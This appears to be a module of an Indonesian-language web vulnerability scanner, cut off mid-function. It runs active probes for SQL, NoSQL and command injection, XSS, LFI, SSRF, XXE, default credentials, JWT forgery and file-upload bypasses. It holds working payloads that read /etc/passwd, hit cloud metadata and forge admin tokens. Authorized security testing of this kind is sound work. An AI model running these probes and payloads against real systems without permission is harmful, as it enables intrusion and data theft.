import base64
import json
import re
import ssl
import socket
import string
import random
import time

from urllib.parse import urlparse, quote

from core import (add_finding, log, req, tick, get_params, rebuild, b64d, jwt_hunt,
                  jwt_crack, baseline, count_outside_baseline, strip_volatile, is_soft404, is_waf_block)
from data import DEFAULT_CREDS, WAF_SIG

SQLI_PAYLOADS = [
    "'", "\"", "' OR '1'='1", "1' AND '1'='1", "1; SELECT 1--",
    "') OR ('1'='1", "1' ORDER BY 99--", "' UNION SELECT NULL--",
    "1 AND 1=1", "-1 UNION SELECT 1,2,3--",
]
SQL_ERRORS = [
    r"you have an error in your sql syntax", r"warning:.*mysql", r"mysqli?_",
    r"unclosed quotation mark", r"quoted string not properly terminated",
    r"pg_query\(", r"pg_exec\(", r"ora-\d{5}", r"oracle error",
    r"sqlstate\[", r"microsoft ole db", r"odbc sql server driver",
    r"sqlite3\.", r"sqlite::", r"database error", r"syntax error at or near",
    r"supplied argument is not a valid", r"mysql_num_rows", r"valid MySQL result",
    r"SQLITE_ERROR",
]
SQLI_BOOL = [("' AND 1=1--", "' AND 1=2--"), ("\" AND 1=1--", "\" AND 1=2--"), (" AND 1=1--", " AND 1=2--")]

SSTI_PAYLOADS = ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "{{7*'7'}}", "{{config}}"]
CMDI_PAYLOADS = ["; sleep 4", "| sleep 4", "|| sleep 4", "& sleep 4"]
SSRF_PARAMS = re.compile(r"^(url|uri|path|link|src|href|feed|image|img|dest|destination|redirect|callback|host|domain|proxy|fetch|load|page|site|addr|address|endpoint|target|cont|continue)$", re.I)
SSRF_PAYLOADS = [
    "http://127.0.0.1:9/", "http://localhost:9/", "http://[::1]:9/",
    "http://169.254.169.254/latest/meta-data/", "file:///etc/passwd",
]
SSRF_MARKERS = [
    "connection refused", "unable to connect", "curl:", "timed out",
    "no route to host", "name or service not known", "amzn1",
    "meta-data", "root:x:0:0", "ami-id", "iam/security-credentials",
]
LFI_PAYLOADS = [
    "../../../../../../etc/passwd",
    "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "....//....//....//etc/passwd",
    "php://filter/convert.base64-encode/resource=index.php",
    "/etc/passwd", "..\\..\\..\\windows\\win.ini", "file:///etc/passwd",
]
LFI_MARKERS = [b"root:x:0:0", b"[extensions]", b"PD9waHA", b"[fonts]"]
XXE_BODIES = [
    '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>',
    '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><r>&xxe;</r>',
]
XXE_PATHS = ["/", "/api", "/xml", "/feed", "/webhook", "/soap", "/wsdl", "/import", "/api/v1/xml", "/rpc"]


def check_sqli(url, session, timeout=10):
    params = get_params(url)
    base = url.split("?")[0]
    if not params:
        params = [("id", "1")]
    for name, _v in params[:4]:
        bl_t0 = time.time()
        bl_r = req(session, rebuild(base, params, {name: "1"}), timeout=timeout)
        base_dt = time.time() - bl_t0
        base_code = bl_r.status_code if bl_r is not None else 200
        base_txt = bl_r.text if bl_r is not None else ""
        for pay in SQLI_PAYLOADS:
            r = req(session, rebuild(base, params, {name: pay}), timeout=timeout)
            if r is None or is_waf_block(r, base_code, base_txt):
                continue
            if re.search(r"(format|invalid).{0,30}(email|json)|email wajib|tidak valid", r.text[:2000], re.I) and "@" not in pay:
                log(f"SQLi: param `{name}` tervalidasi sebelum query", "yellow")
                break
            for err in SQL_ERRORS:
                if re.search(err, r.text[:120000], re.I):
                    add_finding("CRITICAL", "SQL Injection (error-based)", f"Param `{name}` memantulkan error DB", urlparse(base).path, {"payload": pay}, confidence="confirmed", proof={"payload": pay, "error": err})
                    return True
        consistent = 0
        for t, f in SQLI_BOOL:
            diffs = []
            for _ in range(3):
                r1 = req(session, rebuild(base, params, {name: "1" + t}), timeout=timeout)
                r2 = req(session, rebuild(base, params, {name: "1" + f}), timeout=timeout)
                if r1 is None or r2 is None:
                    continue
                a, b = strip_volatile(r1.text), strip_volatile(r2.text)
                diffs.append(abs(len(a) - len(b)) > max(30, len(b) * 0.15))
            if diffs and all(diffs):
                consistent += 1
        if consistent >= 1:
            add_finding("HIGH", "SQL Injection (boolean blind)", f"Param `{name}`: beda TRUE vs FALSE konsisten 3x", urlparse(base).path, proof={"true": t, "false": f}, confidence="confirmed")
            return True
        for pay, wait in (("' AND SLEEP(3)-- -", 3), ("' AND pg_sleep(3)-- -", 3), ("'; WAITFOR DELAY '0:0:3'-- -", 3)):
            thresh = max(wait + 1.5, base_dt + wait)
            t0 = time.time()
            r1 = req(session, rebuild(base, params, {name: pay}), timeout=timeout + 5)
            dt = time.time() - t0
            if r1 is not None and not is_waf_block(r1, base_code, base_txt) and dt >= thresh:
                t1 = time.time()
                r2 = req(session, rebuild(base, params, {name: pay}), timeout=timeout + 5)
                dt2 = time.time() - t1
                if r2 is not None and dt2 >= thresh:
                    add_finding("CRITICAL", "SQL Injection (time-based)", f"Param `{name}`: tertunda konsisten 2x ({dt:.1f}s, {dt2:.1f}s)", urlparse(base).path, {"payload": pay}, confidence="confirmed")
                    return True
    log("SQLi: tidak terdeteksi", "green")
    return False


def check_xss(url, session, timeout=10):
    canary = "x" + "".join(random.choices(string.ascii_lowercase, k=10))
    payloads = [
        f'\"><svg/onload=alert("{canary}")>',
        f"';alert('{canary}');//",
        f"<img src=x onerror=alert('{canary}')>",
        f"<script>fetch('//{canary}')</script>",
        f"\"><img src=1 onerror=alert`{canary}`>",
    ]
    params = get_params(url)
    base = url.split("?")[0]
    if not params:
        for p in ("q", "s", "search", "name", "id", "page", "lang", "ref"):
            r = req(session, f"{base}?{p}=testvalue", timeout=timeout)
            if r is not None and "testvalue" in r.text:
                params.append((p, "testvalue"))
        if not params:
            log("XSS: tidak ada param reflektif", "yellow")
            return False
    for name, _v in params[:6]:
        for pay in payloads:
            r = req(session, rebuild(base, params, {name: pay}), timeout=timeout)
            if r is None or is_waf_block(r):
                continue
            ct = (r.headers.get("Content-Type") or "").lower()
            if ct and not any(x in ct for x in ("html", "xhtml", "svg")):
                continue
            body = r.text
            if pay in body:
                ctx = "HTML"
                i = body.find(pay)
                around = body[max(0, i - 40):i]
                if re.search(r"<script[^>]*>[^<]*$", around, re.I):
                    ctx = "JS"
                elif re.search(r"[\"'][^\"']*$", around):
                    ctx = "atribut"
                add_finding("HIGH", "Reflected XSS", f"Param `{name}` memantulkan payload UTUH (konteks {ctx})", urlparse(base).path, {"payload": pay[:70], "context": ctx, "param": name}, confidence="confirmed", proof={"payload": pay[:70], "status": r.status_code})
                return True
            if canary in body:
                log(f"XSS: canary ter-refleksi TAPI payload tidak utuh di `{name}` (kemungkinan ter-encode/strip) — bukan XSS", "yellow")
                continue
    log("Reflected XSS: tidak terdeteksi", "green")
    return False


def check_lfi(url, session, timeout=10):
    params = get_params(url)
    base = url.split("?")[0]
    if not params:
        log("LFI: tidak ada parameter", "yellow")
        return False
    for name, _v in params[:4]:
        for pay in LFI_PAYLOADS:
            r = req(session, rebuild(base, params, {name: pay}), timeout=timeout)
            if r is None:
                continue
            if any(m in r.content for m in LFI_MARKERS):
                add_finding("CRITICAL", "Local File Inclusion", f"Param `{name}` menarik file sistem", urlparse(base).path, {"payload": pay})
                return True
    log("LFI: tidak terdeteksi", "green")
    return False


def check_ssti(url, session, timeout=10):
    params = get_params(url)
    base = url.split("?")[0]
    if not params:
        for p in ("name", "q", "template", "page", "title"):
            r = req(session, f"{base}?{p}=tst", timeout=timeout)
            if r is not None and "tst" in r.text:
                params.append((p, "tst"))
    if not params:
        log("SSTI: tidak ada param", "yellow")
        return False
    for name, _v in params[:4]:
        bl = baseline(session, rebuild(base, params, {name: "ssti-baseline"}), timeout=timeout)
        base_text = bl[1] if bl else ""
        base_code = bl[0].status_code if bl else 200
        proofs = []
        for pay, expected in (("{{7*7}}", "49"), ("${7*7}", "49"), ("<%= 7*7 %>", "49"), ("{{7*'7'}}", "777777777")):
            r = req(session, rebuild(base, params, {name: pay}), timeout=timeout)
            if r is None or is_waf_block(r, base_code, base_text):
                continue
            body = r.text
            if pay in body:
                continue
            if not re.search(rf"(?<!\d){re.escape(expected)}(?!\d)", body):
                continue
            if re.search(rf"(?<!\d){re.escape(expected)}(?!\d)", base_text):
                continue
            ok, _pos = count_outside_baseline(base_text, body, expected)
            if not ok:
                continue
            proofs.append(pay)
        if len(proofs) >= 2:
            add_finding("CRITICAL", "SSTI (Server-Side Template Injection)", f"Param `{name}` mengevaluasi {len(proofs)} ekspresi ({', '.join(proofs)})", urlparse(base).path, {"param": name, "method": "GET", "payloads": proofs}, confidence="confirmed")
            return True
        if len(proofs) == 1:
            add_finding("MEDIUM", "SSTI (perlu verifikasi)", f"Param `{name}`: 1 ekspresi ({proofs[0]}) dievaluasi", urlparse(base).path, {"param": name, "method": "GET", "payloads": proofs}, confidence="suspected")
    log("SSTI: tidak terdeteksi", "green")
    return False


def check_cmdi(url, session, timeout=15):
    params = get_params(url)
    base = url.split("?")[0]
    if not params:
        log("CMDi: tidak ada param", "yellow")
        return False
    t0 = time.time()
    req(session, rebuild(base, params, {}), timeout=timeout)
    baseline = time.time() - t0
    for name, _v in params[:3]:
        for pay in CMDI_PAYLOADS:
            t0 = time.time()
            req(session, rebuild(base, params, {name: "1" + pay}), timeout=timeout + 6)
            dt = time.time() - t0
            if dt - baseline > 3.0:
                add_finding("CRITICAL", "Command Injection (time-based)", f"Param `{name}`: tertunda {dt:.1f}s (baseline {baseline:.1f}s)", urlparse(base).path, {"payload": pay})
                return True
    log("CMDi: tidak terdeteksi", "green")
    return False


def check_ssrf(url, session, timeout=12):
    params = get_params(url)
    base = url.split("?")[0]
    cands = [k for k, _ in params if SSRF_PARAMS.match(k)]
    if not cands:
        log("SSRF: tidak ada param url-like", "yellow")
        return False
    for name in cands[:3]:
        for pay in SSRF_PAYLOADS:
            r = req(session, rebuild(base, params, {name: pay}), timeout=timeout)
            if r is None:
                continue
            body = r.text[:80000]
            for m in SSRF_MARKERS:
                if m.lower() in body.lower():
                    sev = "CRITICAL" if m in ("meta-data", "root:x:0:0") else "HIGH"
                    add_finding(sev, "Server-Side Request Forgery (SSRF)", f"Param `{name}` memicu akses internal", urlparse(base).path, {"payload": pay})
                    return True
    log("SSRF: tidak terdeteksi", "green")
    return False


def check_open_redirect(url, session, timeout=10):
    params = get_params(url)
    base = url.split("?")[0]
    targets = [k for k, _ in params if re.search(r"redirect|url|next|dest|return|goto|link|target|continue|forward|out|view|rurl", k, re.I)]
    if not targets:
        log("Open redirect: tidak ada kandidat param", "yellow")
        return False
    for name in targets[:3]:
        for evil in ("https://evil.example.com", "//evil.example.com", "/\\evil.example.com"):
            r = req(session, rebuild(base, params, {name: evil}), allow_redirects=False, timeout=timeout)
            if r is not None and r.status_code in (301, 302, 303, 307, 308):
                loc = r.headers.get("Location", "")
                if "evil.example.com" in loc:
                    add_finding("MEDIUM", "Open Redirect", f"Param `{name}` redirect ke domain eksternal", urlparse(base).path, {"location": loc, "param": name})
                    return True
    log("Open redirect: tidak terdeteksi", "green")
    return False


def check_cors(url, session, timeout=10):
    for origin in ("https://evil.example.com", "null"):
        try:
            r = session.get(url, headers={"Origin": origin}, timeout=timeout, verify=False)
        except Exception:
            continue
        tick()
        acao = r.headers.get("Access-Control-Allow-Origin", "")
        acac = r.headers.get("Access-Control-Allow-Credentials", "")
        if acao == origin and acac.lower() == "true":
            add_finding("HIGH", "CORS misconfiguration (credentialed)", f"Origin dipantulkan + credentials:true ({origin})")
            return True
        elif acao == origin:
            add_finding("MEDIUM", "CORS reflection", f"ACAO memantulkan origin: {origin}")
            return True
        elif acao == "*":
            log("ACAO: * (wildcard)", "cyan")
    log("CORS misconfig: tidak terdeteksi", "green")
    return False


def check_crlf(url, session, timeout=10):
    base = url.split("?")[0]
    marker = "crlf" + "".join(random.choices(string.ascii_lowercase, k=6))
    r = req(session, base + f"%0d%0aX-Inj:{marker}", allow_redirects=False, timeout=timeout)
    if r is not None:
        for k, v in r.headers.items():
            if k.lower() == "x-inj" and marker in v:
                add_finding("HIGH", "CRLF Injection", "Header respons bisa dimanipulasi")
                return True
    log("CRLF: tidak terdeteksi", "green")
    return False


def check_xxe(root, session, timeout=10, safe=False):
    paths = XXE_PATHS
    if safe:
        paths = [p for p in XXE_PATHS if p not in ("/", "/api", "/import", "/rpc")]
        log(f"XXE: mode safe -> hanya {len(paths)} path XML", "yellow")
    for p in paths:
        for body in XXE_BODIES:
            tick()
            try:
                r = session.post(root + p, data=body, headers={"Content-Type": "application/xml"}, timeout=timeout, verify=False, allow_redirects=False)
            except Exception:
                continue
            if r is None:
                continue
            if "root:x:0:0" in r.text:
                add_finding("CRITICAL", "XML External Entity (XXE)", "File /etc/passwd bocor", p)
                return True
            if p != "/" and r.status_code == 200 and len(r.text) < 300 and re.match(r"^[a-z0-9\-\.]+$", r.text.strip()):
                add_finding("CRITICAL", "XML External Entity (XXE)", f"Isi /etc/hostname bocor: {r.text.strip()}", p)
                return True
    log("XXE: tidak terdeteksi", "green")
    return False


def _is_real_introspection(resp):
    """True hanya bila respons JSON GraphQL yang benar-benar berisi schema."""
    if resp is None or resp.status_code != 200:
        return False
    ct = (resp.headers.get("Content-Type") or "").lower()
    if "json" not in ct:
        return False
    try:
        data = resp.json()
    except Exception:
        return False
    if not isinstance(data, dict):
        return False
    d = data.get("data")
    if not isinstance(d, dict):
        return False
    schema = d.get("__schema")
    if not isinstance(schema, dict):
        return False
    return bool(schema.get("types") or schema.get("queryType"))


def check_graphql(root, session, timeout=10):
    payload = {"query": "{__schema{queryType{name}types{name}}}"}
    for p in ("/graphql", "/api/graphql", "/v1/graphql", "/v2/graphql", "/query", "/gql"):
        tick()
        try:
            r = session.post(root + p, json=payload, timeout=timeout, verify=False)
        except Exception:
            r = None
        if _is_real_introspection(r):
            add_finding("HIGH", "GraphQL introspection aktif", "Schema bisa di-dump penuh", p,
                        confidence="confirmed")
            return True
        try:
            r2 = session.get(root + p + "?query=%7B__schema%7Btypes%7Bname%7D%7D%7D",
                             timeout=timeout, verify=False)
        except Exception:
            r2 = None
        if _is_real_introspection(r2):
            add_finding("HIGH", "GraphQL introspection aktif", "Introspection via GET", p,
                        confidence="confirmed")
            return True
    log("GraphQL: tidak terdeteksi (butuh JSON schema valid)", "green")
    return False


def check_http_methods(url, session, timeout=10, safe=False):
    try:
        tick()
        r = session.options(url, timeout=timeout, verify=False)
        allow = r.headers.get("Allow", r.headers.get("Access-Control-Allow-Methods", ""))
        if allow:
            log(f"HTTP methods: {allow}", "cyan")
            advertised = [m for m in ("PUT", "DELETE", "TRACE", "PATCH") if m in allow.upper()]
            if advertised:
                add_finding("INFO", "Method diiklankan (Allow)",
                            f"{', '.join(advertised)} di {urlparse(url).path or '/'} (uji bukti di bawah)",
                            urlparse(url).path, confidence="confirmed")
    except Exception:
        pass
    if safe:
        log("HTTP methods: PUT/DELETE/TRACE dilewati (--safe)", "yellow")
        return
    for m in ("PUT", "TRACE"):
        try:
            tick()
            r2 = session.request(m, url, timeout=timeout, verify=False)
            if r2.status_code not in (405, 501, 403, 404):
                if m == "PUT":
                    marker = "vulnex_" + "".join(random.choices(string.ascii_lowercase, k=8)) + ".txt"
                    probe = url.rstrip("/") + "/" + marker
                    pw = session.request("PUT", probe, data=b"vulnex-canary", timeout=timeout, verify=False)
                    rb = session.get(probe, timeout=timeout, verify=False)
                    if rb is not None and rb.status_code == 200 and "vulnex-canary" in rb.text:
                        add_finding("CRITICAL", "Arbitrary File Write (PUT)", "PUT sukses dibaca kembali", probe, confidence="confirmed")
                        try:
                            session.delete(probe, timeout=5, verify=False)
                        except Exception:
                            pass
                    else:
                        log(f"PUT {r2.status_code} di {urlparse(url).path or '/'} (tanpa bukti tulis) -> INFO", "cyan")
                        try:
                            session.delete(probe, timeout=5, verify=False)
                        except Exception:
                            pass
                        add_finding("INFO", "Method PUT diterima", f"HTTP {r2.status_code} tanpa bukti tulis", urlparse(url).path)
                else:
                    add_finding("LOW", f"Method {m} diterima", f"HTTP {r2.status_code}", urlparse(url).path)
        except Exception:
            pass


def check_webdav_write(root, session, timeout=10):
    marker = "vulnex_" + "".join(random.choices(string.ascii_lowercase, k=8))
    for p in ("/", "/uploads/", "/tmp/", "/files/", "/media/"):
        tick()
        try:
            r = session.request("PUT", root + p + marker + ".txt", data=f"write-test-{marker}", timeout=timeout, verify=False, allow_redirects=False)
        except Exception:
            continue
        if r.status_code in (200, 201, 204):
            tick()
            g = session.get(root + p + marker + ".txt", timeout=timeout, verify=False)
            if g is not None and g.status_code == 200 and marker in g.text:
                add_finding("CRITICAL", "Arbitrary File Write (PUT/WebDAV)", "PUT sukses — bisa upload webshell", p + marker + ".txt")
                try:
                    session.delete(root + p + marker + ".txt", timeout=5, verify=False)
                except Exception:
                    pass
                return True
    log("PUT/WebDAV: tidak terdeteksi", "green")
    return False


def check_clickjacking(url, session, timeout=10):
    r = req(session, url, timeout=timeout)
    if r is None:
        return
    h = {k.lower(): v for k, v in r.headers.items()}
    if "x-frame-options" not in h and "frame-ancestors" not in h.get("content-security-policy", ""):
        add_finding("MEDIUM", "Clickjacking", "Tidak ada X-Frame-Options maupun CSP frame-ancestors")


def check_jwt(url, session, timeout=10):
    tok = jwt_hunt(session, url, timeout)
    if not tok:
        return
    try:
        head = json.loads(b64d(tok.split(".")[0]))
        pay = json.loads(b64d(tok.split(".")[1]))
    except Exception:
        return
    alg = head.get("alg", "")
    if alg.lower() == "none":
        add_finding("CRITICAL", "JWT alg:none", "Token diterima tanpa signature — bisa dipalsukan")
    elif alg.upper() == "HS256":
        add_finding("MEDIUM", "JWT HS256", "Rentan crack offline — uji wordlist secret", extra={"token": tok[:40]})
        jwt_crack(tok)
    add_finding("INFO", "JWT terdeteksi", f"alg={alg}, claims={list(pay)[:8]}")


def check_basic_auth(root, session, paths, timeout=8, tries=14):
    for p in paths[:6]:
        try:
            tick()
            r = session.get(root + p, timeout=timeout, verify=False, allow_redirects=False)
        except Exception:
            continue
        if r is None or r.status_code != 401:
            continue
        if "basic" not in r.headers.get("WWW-Authenticate", "").lower():
            continue
        log(f"401 Basic auth di {p} — uji default credential", "yellow")
        for user, pw in DEFAULT_CREDS[:tries]:
            tick()
            try:
                rr = session.get(root + p, auth=(user, pw), timeout=timeout, verify=False, allow_redirects=False)
            except Exception:
                continue
            if rr is not None and rr.status_code == 200:
                add_finding("CRITICAL", "Default credentials valid (HTTP Basic)", f"{user}:{pw} diterima di {p}", p, {"cred": f"{{user}}:{pw}".replace("{{user}}", user)})
                return True
        add_finding("LOW", "Endpoint butuh auth", f"HTTP 401 Basic di {p} (default creds gagal)", p)
    return False


def check_waf_and_ratelimit(root, session, timeout=10):
    waf_hit = None
    blocked = 0
    statuses = []
    for _ in range(12):
        tick()
        try:
            r = session.get(root + f"/?s={quote('<script>alert(1)</script>')}", timeout=timeout, verify=False)
            statuses.append(r.status_code)
            if r.status_code in (403, 406, 429, 503):
                blocked += 1
            if r.status_code == 429:
                add_finding("INFO", "Rate limiting aktif", "429 terdeteksi setelah request berulang")
            blob = (r.text[:4000] + str(r.headers))
            if r.status_code in (403, 406, 429, 503):
                for name, pats in WAF_SIG.items():
                    if any(re.search(pat, blob, re.I) for pat in pats):
                        waf_hit = name
                        break
            if waf_hit:
                break
        except Exception:
            break
    if waf_hit:
        add_finding("INFO", "WAF terdeteksi", f"{waf_hit} memblokir payload — antisipasi bypass")
    if blocked and statuses and blocked >= len(statuses):
        add_finding("LOW", "Payload diblokir WAF/hardening", f"{blocked}/{len(statuses)} request diblokir", confidence="confirmed")


def check_csrf_pages(root, session, timeout=10):
    for p in ("/login", "/wp-login.php", "/signin", "/admin/login"):
        r = req(session, root + p, timeout=timeout)
        if r is None or r.status_code != 200:
            continue
        for f in re.findall(r"<form[^>]*>.*?</form>", r.text, re.I | re.S):
            if re.search(r"method=[\"']?post", f, re.I) and not re.search(r"(csrf|nonce|_token|authenticity_token)", f, re.I):
                add_finding("INFO", "Form login POST tanpa token CSRF", "Biasanya tidak rentan untuk aplikasi Bearer/SameSite", p, confidence="confirmed")
                return True
    return False


def _shape(obj):
    if isinstance(obj, dict):
        return {k: type(v).__name__ for k, v in obj.items()}
    if isinstance(obj, list) and obj:
        return "list:" + ",".join(sorted(_shape(obj[0]).keys())) if isinstance(obj[0], dict) else "list"
    return type(obj).__name__


SKIP_KEYS = re.compile(r"(?i)timestamp|updated|created|date|version|etag|nonce|token|id$")


def check_idor(url, session, timeout=10):
    params = get_params(url)
    path = urlparse(url).path
    if not path.startswith("/api") and "json" not in (params and "" or ""):
        pass
    numeric = [(k, v) for k, v in params if re.match(r"^\d+$", v) and re.search(r"(?i)id|user|account|order|invoice|doc|file|item|uid|pid", k)]
    if not numeric:
        return False
    base = url.split("?")[0]
    for name, val in numeric[:2]:
        v1 = int(val)
        bodies = {}
        for off in (0, 1, 2):
            r = req(session, rebuild(base, params, {name: str(v1 + off)}), timeout=timeout)
            if r is None:
                bodies = {}
                break
            if r.status_code == 401:
                add_finding("LOW", "IDOR kandidat (butuh token)", f"Param `{name}` butuh auth pada {path}", path)
                bodies = {}
                break
            if r.status_code != 200:
                bodies = {}
                break
            try:
                bodies[v1 + off] = json.loads(r.text)
            except Exception:
                bodies = {}
                break
        if len(bodies) < 3:
            continue
        shapes = [_shape(b) for b in bodies.values()]
        shape_same = all(s == shapes[0] for s in shapes)
        vals = []
        for b in bodies.values():
            obj = b.get("data", b) if isinstance(b, dict) else b
            vals.append(json.dumps(obj, sort_keys=True))
        distinct = len(set(vals)) == 3
        if shape_same and distinct:
            add_finding("MEDIUM", "IDOR potensial",
                        f"Param `{name}`: id {v1},{v1+1},{v1+2} semuanya 200, struktur sama, isi beda",
                        path, confidence="suspected")
            return True
    return False


def check_wp(root, session, timeout=10):
    r = req(session, root + "/?author=1", allow_redirects=True, timeout=timeout)
    if r is not None and r.status_code == 200 and "/author/" in r.url:
        add_finding("LOW", "WP user enumeration", f"Author ID 1 -> {r.url}")
    r2 = req(session, root + "/xmlrpc.php", data=b"<?xml version='1.0'?><methodCall><methodName>system.listMethods</methodName></methodCall>", headers={"Content-Type": "text/xml"}, timeout=timeout)
    if r2 is not None and r2.status_code == 200 and "methodResponse" in r2.text:
        add_finding("MEDIUM", "xmlrpc.php aktif", "Brute-force massal & amplification")
    r3 = req(session, root + "/wp-json/wp/v2/users", timeout=timeout)
    if r3 is not None and r3.status_code == 200 and r3.text.strip().startswith("["):
        try:
            users = json.loads(r3.text)
            if users:
                add_finding("LOW", "WP user enumeration", "REST API user: " + ", ".join(u.get("slug", "?") for u in users[:10]))
        except Exception:
            pass


def check_tls(url, session):
    p = urlparse(url)
    if p.scheme != "https" or not p.hostname:
        return
    try:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        with socket.create_connection((p.hostname, p.port or 443), timeout=5) as sock:
            with ctx.wrap_socket(sock, server_hostname=p.hostname) as s:
                ver = s.version()
                der = s.getpeercert(True)
        if ver in ("TLSv1", "TLSv1.1", "SSLv3") or (ver or "").startswith("TLSv1.0"):
            add_finding("MEDIUM", "TLS versi lama", f"Negotiated: {ver}")
        else:
            log(f"TLS: {ver}", "green")
        try:
            crt = ssl.DER_cert_to_PEM_cert(der)
            exp = re.search(r"Not After ?: (.+)", crt)
            if exp:
                add_finding("INFO", "Sertifikat TLS", f"Berlaku sampai {exp.group(1).strip()}")
        except Exception:
            pass
    except Exception as e:
        log(f"TLS check gagal: {e}", "yellow")

NOSQL_PAYLOADS = [
    {"$ne": ""},
    {"$gt": ""},
    {"$regex": "^.*$"},
    {"$exists": True},
    {"$ne": None},
]
NOSQL_MARKERS = re.compile(
    r'(\$oid|\$number|\$date|"_id"\s*:|ObjectId\(|jsonwebtoken|jwt malformed|"role"\s*:\s*"admin")', re.I)


def inject_query(base, params, name, value):
    d = {k: v for k, v in params}
    d[name] = value
    return base + "?" + "&".join(f"{k}={quote(str(v))}" for k, v in d.items())


def check_nosqli(root, targets, session, timeout=12, safe=False):
    """NoSQL/JSON injection: kirim operator Mongo di field JSON body & query."""
    if safe:
        log("NoSQLi: dilewati (--safe, menghindari POST ke endpoint tulis)", "yellow")
        return False
    cands = [t for t in targets if t["kind"] in ("form-post", "openapi-body")][:10]
    if not cands:
        cands = [t for t in targets if t["kind"].startswith("form") or t["kind"] == "query"][:6]
    if not cands:
        log("NoSQLi: tidak ada target body", "yellow")
        return False
    for t in cands:
        base, params, name = t["url"], get_params(t["url"]), t["param"]
        if not params:
            params = [(name, "")]
        # 1) query-string operator
        for payload in ({"$ne": ""}, {"$gt": ""}):
            u = inject_query(base, params, name, json.dumps(payload).replace('"', "%22").replace("{", "%7B").replace("}", "%7D"))
            r = req(session, u, timeout=timeout)
            if r is not None and r.status_code == 200 and NOSQL_MARKERS.search(r.text[:40000]):
                add_finding("HIGH", "NoSQL Injection (query)",
                            f"Param `{name}` menerima operator Mongo -> data terbuka", urlparse(base).path,
                            confidence="confirmed", proof={"payload": str(payload)})
                return True
        # 2) JSON body operator
        body = {name: {"$ne": ""}}
        for k, v in params:
            if k != name:
                body[k] = v
        r = req(session, base, method="POST", json=body,
                headers={"Content-Type": "application/json"}, timeout=timeout)
        if r is not None and r.status_code in (200, 201) and NOSQL_MARKERS.search(r.text[:40000]):
            add_finding("HIGH", "NoSQL Injection (body JSON)",
                        f"Field `{name}` menerima operator $ne", urlparse(base).path,
                        confidence="confirmed", proof={"payload": str(body)})
            return True
    log("NoSQLi: tidak terdeteksi", "green")
    return False


def _jwt_forge(tok, mode):
    h, p = tok.split(".")[0], tok.split(".")[1]
    import base64 as _b
    def enc(o):
        return _b.urlsafe_b64encode(json.dumps(o, separators=(",", ":")).encode()).rstrip(b"=").decode()
    if mode == "none":
        head = enc({"alg": "none", "typ": "JWT"})
        pay = json.loads(b64d(p))
        pay.update({"role": "admin", "admin": True, "scope": "admin"})
        return f"{head}.{enc(pay)}."
    if mode == "strip":
        return f"{h}.{p}."
    if mode == "kid":
        head = json.loads(b64d(h))
        head["kid"] = "../../../../../dev/null"
        pay = json.loads(b64d(p))
        pay.update({"role": "admin", "admin": True})
        return f"{enc(head)}.{enc(pay)}."
    if mode == "jwk":
        head = json.loads(b64d(h))
        head["jwk"] = {"kty": "oct", "k": _b.urlsafe_b64encode(b"x" * 32).rstrip(b"=").decode()}
        pay = json.loads(b64d(p))
        pay.update({"role": "admin", "admin": True})
        return f"{enc(head)}.{enc(pay)}."
    return None


def check_jwt_active(root, session, endpoints=None, timeout=12):
    """Kirim token hasil forgery ke endpoint 401 — bukti nyata, bukan sekadar baca header."""
    from core import set_module as _sm
    _sm("jwt-active")
    cands = [e for e in (endpoints or []) if e.startswith("/api")]
    for probe in ("/api/auth/me", "/api/me", "/api/user", "/api/profile", "/api/admin", "/api/dashboard"):
        if probe not in cands:
            cands.append(probe)
    tok = None
    for ep in cands[:6]:
        tok = jwt_hunt(session, root + ep, timeout)
        if tok:
            break
    if not tok:
        log("JWT aktif: tidak ada token terdeteksi", "yellow")
        return False
    base_status = {}
    hit = False
    for ep in cands[:8]:
        r = req(session, root + ep, headers={"Authorization": f"Bearer {tok}"}, timeout=timeout)
        if r is None:
            continue
        base_status[ep] = r.status_code
        if r.status_code not in (401, 403):
            continue
        for mode in ("none", "strip", "kid", "jwk"):
            forged = _jwt_forge(tok, mode)
            if not forged:
                continue
            tick()
            rr = req(session, root + ep, headers={"Authorization": f"Bearer {forged}"}, timeout=timeout)
            if rr is not None and rr.status_code in (200, 201, 204):
                add_finding("CRITICAL", f"JWT forgery diterima ({mode})",
                            f"{ep}: token {mode} memberi HTTP {rr.status_code} (sebelumnya {base_status[ep]})",
                            ep, confidence="confirmed",
                            proof={"mode": mode, "status": rr.status_code, "base": base_status[ep]})
                hit = True
                break
        if hit:
            break
    if not hit:
        log("JWT aktif: semua forgery ditolak server", "green")
    return hit


# CATATAN: .htaccess sengaja TIDAK dipakai — file itu bisa mengubah/mematahkan
# konfigurasi Apache di direktori tujuan. Semua probe di bawah hanya berisi
# payload alert(document.domain) (PoC, bukan pencurian data).
UPLOAD_BYPASS_NAMES = [
    "vulnex_probe.html",          # ekstensi langsung
    "vulnex_probe.html.png",      # ekstensi ganda (front-end lihat .png)
    "vulnex_probe.png.php",       # ekstensi ganda (back-end eksekusi .php)
    "vulnex_probe.svg",           # SVG XSS
    "vulnex_probe.phtml",         # eksekusi PHP alternatif
    "vulnex_probe.php5",          # eksekusi PHP alternatif
    "vulnex_probe.html;.png",     # path-info / semicolon bypass
]
UPLOAD_SVG = ('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">'
              '<circle r="10"/></svg>')
UPLOAD_HTML = '<html><body><script>alert(document.domain)</script>vulnex</body></html>'


def _upload_ids(resp_text):
    """Ambil kandidat id file dari respons upload (JSON)."""
    import json as _json
    ids = []
    try:
        obj = _json.loads(resp_text or "")
    except Exception:
        return ids

    def walk(o):
        if isinstance(o, dict):
            for k, v in o.items():
                if k.lower() in ("id", "file_id", "fileid", "upload_id", "media_id",
                                 "attachment_id", "uuid", "key") and isinstance(v, (str, int)):
                    ids.append(str(v))
                walk(v)
        elif isinstance(o, list):
            for x in o:
                walk(x)
    walk(obj)
    return list(dict.fromkeys(ids))[:3]


def _try_delete_upload(session, action, served, resp_text, timeout=15):
    """Coba hapus file yang baru diunggah. Return (cleaned, cara, sisa_url)."""
    attempts = []
    if served:
        attempts.append(("DELETE", served))
    ids = _upload_ids(resp_text)
    base = action.rsplit("/", 1)[0]
    for idv in ids:
        for ep in ("/api/uploads/", "/api/media/", "/api/files/",
